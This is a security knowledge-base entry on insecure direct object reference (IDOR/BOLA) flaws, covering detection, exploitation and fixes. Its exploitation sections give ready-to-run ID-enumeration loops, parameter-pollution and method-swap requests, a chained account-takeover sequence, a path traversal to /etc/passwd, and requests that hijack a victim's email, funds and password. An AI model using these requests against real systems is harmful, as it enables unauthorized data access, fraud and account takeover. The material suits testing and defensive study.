# Insecure Direct Object Reference (IDOR) Knowledge Base

## Overview

Insecure Direct Object Reference (IDOR) occurs when an application exposes a reference to an internal implementation object (such as a database key, file path, or directory) through user-accessible parameters without proper authorization checks. Attackers can manipulate these references to access unauthorized resources belonging to other users.

- **OWASP Classification**: A01:2021 - Broken Access Control
- **Also Known As**: BOLA (Broken Object Level Authorization) in API contexts
- **Common Targets**: REST APIs, user profile pages, file download endpoints, order/invoice pages, admin panels with object references
- **Severity**: Medium to High (CVSS 6.5-8.0)
- **Impact**: Unauthorized data access, data modification, data deletion, account takeover, privacy breach

## Detection Methods

### Manual Testing

1. **Create two accounts** (Account A and Account B) for authorization testing
2. **Identify object references**: Look for numeric IDs, UUIDs, or other identifiers in URLs, POST parameters, and API calls
3. **Cross-account testing**: Use Account A's credentials to access Account B's resources by changing the object reference
4. **Increment/decrement IDs**: Try sequential IDs around the known valid ID
5. **Check all HTTP methods**: Test GET, PUT, DELETE, PATCH on the same endpoint with different IDs

### Common IDOR Locations

```
# URL path parameters
/api/users/123/profile
/api/orders/456/details
/api/documents/789/download
/account/settings/123

# Query parameters
/api/getUser?id=123
/download?file_id=456
/invoice?order=789

# POST/PUT body parameters
{"user_id": 123, "action": "update"}
{"account_id": 456, "email": "new@example.com"}

# HTTP headers
X-User-ID: 123
Cookie: user_id=123

# GraphQL variables
query { user(id: 123) { email, phone } }
```

### Automated Detection

```bash
# Autorize (Burp Suite extension)
# 1. Install Autorize from BApp Store
# 2. Set up low-privilege session cookies
# 3. Browse as high-privilege user
# 4. Autorize automatically replays requests with low-privilege cookies

# Using ffuf for ID enumeration
ffuf -u "http://target.com/api/users/FUZZ/profile" -w <(seq 1 1000) -mc 200 -H "Cookie: session=YOUR_SESSION"

# Using Burp Intruder
# Set up request with ID parameter as injection point
# Use sequential number payload
# Compare response sizes/codes

# Manual curl testing
curl -s "http://target.com/api/users/123" -H "Cookie: session=USER_A_SESSION" | jq .
curl -s "http://target.com/api/users/124" -H "Cookie: session=USER_A_SESSION" | jq .
```

### Judgment Criteria

- Response returns data belonging to another user when ID is changed
- Different response status/content when using another user's ID vs a non-existent ID
- No 403/401 response when accessing other users' resources
- Same response structure with different user data when IDs are swapped

## Exploitation Techniques

### Numeric ID Manipulation

```bash
# Sequential ID enumeration
# If your profile is at /api/users/100, try:
GET /api/users/99
GET /api/users/101
GET /api/users/1    # Admin is often ID 1

# Batch enumeration with curl
for i in $(seq 1 100); do
  echo "=== User $i ==="
  curl -s "http://target.com/api/users/$i" -H "Authorization: Bearer YOUR_TOKEN" | head -5
done

# Check different endpoints for the same object
GET /api/users/123/profile
GET /api/users/123/settings
GET /api/users/123/orders
GET /api/users/123/payments
DELETE /api/users/123
PUT /api/users/123 -d '{"role":"admin"}'
```

### UUID/GUID Manipulation

```bash
# UUIDs may seem random but can be leaked via:
# 1. Public profiles or API responses
# 2. URL in email links (password reset, invitations)
# 3. Browser history or referrer headers
# 4. JavaScript source code or API documentation

# If UUIDs are v1 (time-based), they may be predictable
# v1 format: xxxxxxxx-xxxx-1xxx-yxxx-xxxxxxxxxxxx
# The timestamp component can be predicted

# Check if the API endpoint leaks UUIDs
GET /api/users?page=1  # May return other users' UUIDs
GET /api/search?q=john  # Search results may include UUIDs
```

### Parameter Pollution / Swapping

```bash
# Add user_id to requests that don't normally include it
POST /api/update-email
{"email": "new@example.com", "user_id": 123}

# Add to query string
POST /api/update-email?user_id=123
{"email": "new@example.com"}

# Try both body and URL parameter
POST /api/update-email?user_id=MY_ID
{"email": "new@example.com", "user_id": VICTIM_ID}

# HTTP parameter pollution
POST /api/update-email
user_id=MY_ID&user_id=VICTIM_ID&email=new@example.com
```

### Method-Based IDOR

```bash
# Test all HTTP methods on the same endpoint
GET /api/users/123        # Read (may work)
PUT /api/users/123        # Update (may also work)
DELETE /api/users/123     # Delete (may also work)
PATCH /api/users/123      # Partial update

# Some endpoints only check authorization for specific methods
GET /api/admin/users/123    # Returns 403
POST /api/admin/users/123   # May work without auth check
```

### Encoded / Hashed ID Manipulation

```bash
# Base64-encoded IDs
echo -n "user_123" | base64    # dXNlcl8xMjM=
echo -n "user_124" | base64    # dXNlcl8xMjQ=
# Replace the base64 value in the request

# MD5/SHA hashed IDs
# If the ID is md5(username), and you know the username pattern
echo -n "admin" | md5sum       # 21232f297a57a5a743894a0e4a801fc3
echo -n "user1" | md5sum       # 24c9e15e52afc47c225b757e7bee1f9d

# Encrypted IDs
# Check if the encrypted ID can be manipulated
# Try known-plaintext attacks or padding oracle attacks
```

### Chained IDOR

```bash
# Step 1: IDOR to get victim's email
GET /api/users/VICTIM_ID/profile
Response: {"email": "victim@example.com"}

# Step 2: Use email in password reset
POST /api/reset-password
{"email": "victim@example.com"}

# Step 3: IDOR to read reset token
GET /api/users/VICTIM_ID/notifications
Response: {"message": "Reset token: abc123"}

# Step 4: Account takeover
POST /api/reset-password/confirm
{"token": "abc123", "password": "hacked"}
```

### API-Specific IDOR (BOLA)

```bash
# GraphQL IDOR
# Query with different IDs
query {
  user(id: "123") {
    id
    email
    phone
    ssn
  }
}

# GraphQL batch query
query {
  user1: user(id: "1") { email }
  user2: user(id: "2") { email }
  user3: user(id: "3") { email }
}

# REST API - nested resources
GET /api/organizations/1/users/123       # Your user
GET /api/organizations/1/users/124       # Other user
GET /api/organizations/2/users/125       # User in different org

# Check if changing org ID gives access to other organizations
GET /api/organizations/2/documents
```

### File Reference IDOR

```bash
# File download IDOR
GET /download?file=user_123_report.pdf
GET /download?file=user_124_report.pdf

# Path traversal combined with IDOR
GET /download?file=../../../etc/passwd
GET /download?file=../user_124/report.pdf

# Document reference IDOR
GET /api/documents/DOC001
GET /api/documents/DOC002

# Invoice/receipt IDOR
GET /api/invoices/INV-2024-0001
GET /api/invoices/INV-2024-0002
```

### IDOR in Write Operations

```bash
# Modify another user's data
PUT /api/users/VICTIM_ID/profile
{"name": "Hacked", "email": "attacker@evil.com"}

# Delete another user's resources
DELETE /api/users/VICTIM_ID/posts/1

# Transfer funds from another account
POST /api/transfer
{"from_account": "VICTIM_ACCOUNT", "to_account": "ATTACKER_ACCOUNT", "amount": 1000}

# Change another user's password
PUT /api/users/VICTIM_ID/password
{"new_password": "attacker_password"}
```

## Verification Methods

1. **Two-account test**: Use two accounts to confirm cross-account access
2. **Data comparison**: Verify the returned data belongs to a different user
3. **Write verification**: Confirm unauthorized modifications persist
4. **Scope assessment**: Test IDOR across all endpoints and HTTP methods
5. **Evidence collection**:
   - HTTP requests from Account A accessing Account B's data
   - Response bodies showing unauthorized data
   - Side-by-side comparison of legitimate vs unauthorized responses
   - Endpoint list with IDOR status

## Remediation Suggestions

### Quick Mitigations
- Implement server-side authorization checks on every object access
- Replace sequential IDs with UUIDs in public-facing references
- Implement rate limiting on enumeration-prone endpoints
- Log and alert on suspicious access patterns (user accessing many different IDs)

### Root Cause Fixes
- Implement object-level authorization checks in middleware or base controller
- Use the authenticated user's session/token to derive access rights (not client-supplied user IDs)
- Implement a centralized authorization service
- Use indirect references (map user-specific tokens to internal IDs server-side)
- Apply the principle of least privilege in API design
- Implement comprehensive access control tests in CI/CD pipeline
- Use authorization frameworks (e.g., Casbin, OPA, Spring Security)
- Audit all API endpoints for authorization checks
